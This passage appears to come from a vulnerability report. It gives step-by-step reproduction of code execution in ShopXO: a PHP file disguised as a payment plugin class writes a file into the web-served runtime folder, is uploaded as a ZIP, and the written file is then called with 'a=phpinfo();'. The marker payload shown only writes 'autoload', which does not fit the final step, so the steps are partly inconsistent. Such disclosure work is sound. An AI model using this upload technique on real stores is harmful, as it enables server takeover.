Create a new file named `AuditPoc.php` with the following content:

```php
<?php
namespace payment;

file_put_contents(ROOT.'runtime/payment_upload_poc.php', "autoload\n", FILE_APPEND);

class AuditPoc
{
public function __construct($params = [])
{
    return [];
}

public function Config()
{
    return [];
}

public function Pay($params = [])
{
    return [];
}

public function Respond($params = [])
{
    return [];
}
}
```

![image-20260423183447753](https://ylikenimages.oss-cn-beijing.aliyuncs.com/images/202604231834914.png)

Then compress it into a ZIP archive.

![image-20260423183635804](https://ylikenimages.oss-cn-beijing.aliyuncs.com/images/202604231836837.png)

Then upload the payment plugin.

![image-20260423183119916](https://ylikenimages.oss-cn-beijing.aliyuncs.com/images/202604231836656.png)

![image-20260423183726756](https://ylikenimages.oss-cn-beijing.aliyuncs.com/images/202604231837843.png)

Then visit `http://shopxo-master/runtime/payment_upload_poc.php?a=phpinfo();`

![image-20260423183821347](https://ylikenimages.oss-cn-beijing.aliyuncs.com/images/202604231838610.png)
